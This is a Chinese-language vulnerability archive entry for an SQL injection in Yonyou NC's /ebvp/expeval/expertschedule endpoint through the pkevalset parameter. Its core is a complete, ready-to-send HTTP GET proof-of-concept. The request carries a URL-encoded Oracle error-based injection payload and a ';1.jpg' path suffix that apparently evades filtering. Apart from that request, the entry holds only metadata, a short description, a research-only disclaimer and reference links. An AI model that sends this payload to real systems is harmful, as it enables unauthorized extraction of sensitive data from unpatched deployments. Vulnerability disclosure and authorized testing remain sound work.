---
title: 用友NC /expertschedule 路径存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2024-01-19'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/39d69ac1-2079-4d96-a9a7-efb61b95d4a1
biupoc_url: https://poc.biu.life/ti/g1AZ9rtFLZAzSAGj8WCoYQQNoQXEutWG163WSOUSCa1CPpQ17nSeqXZZeyXkePul47TSW21-XjLQWjM2WPPTcGHuSQWFUN1zTp2-GW_6zw
references:
- https://mrxn.net/jswz/yonyou-nc-evalschedule-pkevalset-sqli.html
- https://www.gm7.org/archives/31921
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-agent-sqli.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-process%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01110
---

# 用友NC /expertschedule 路径存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g1AZ9rtFLZAzSAGj8WCoYQQNoQXEutWG163WSOUSCa1CPpQ17nSeqXZZeyXkePul47TSW21-XjLQWjM2WPPTcGHuSQWFUN1zTp2-GW_6zw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2024-01-19
- **PoC 状态**：Public

## 描述

用友NC系统，电子商务平台的pkevalset参数存在SQL注入漏洞，可导致敏感数据泄露

## PoC

```http
GET /ebvp/expeval/expertschedule;1.jpg?pkevalset=1%27+AND+6248%3D%28SELECT+UPPER%28XMLType%28CHR%2860%29%7C%7CCHR%2858%29%7C%7CCHR%28113%29%7C%7CCHR%28107%29%7C%7CCHR%28120%29%7C%7CCHR%28122%29%7C%7CCHR%28113%29%7C%7C%28SELECT+%28CASE+WHEN+%286248%3D6248%29+THEN+1+ELSE+0+END%29+FROM+DUAL%29%7C%7CCHR%28113%29%7C%7CCHR%28112%29%7C%7CCHR%28118%29%7C%7CCHR%2898%29%7C%7CCHR%28113%29%7C%7CCHR%2862%29%29%29+FROM+DUAL%29--+QtwN HTTP/1.1
```

独立文件：[`pocs/2024/2024_用友nc-expertschedule-路径存在sql注入漏洞.http`](../../pocs/2024/2024_用友nc-expertschedule-路径存在sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/39d69ac1-2079-4d96-a9a7-efb61b95d4a1
- https://mrxn.net/jswz/yonyou-nc-evalschedule-pkevalset-sqli.html
- https://www.gm7.org/archives/31921
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-agent-sqli.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-process%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01110
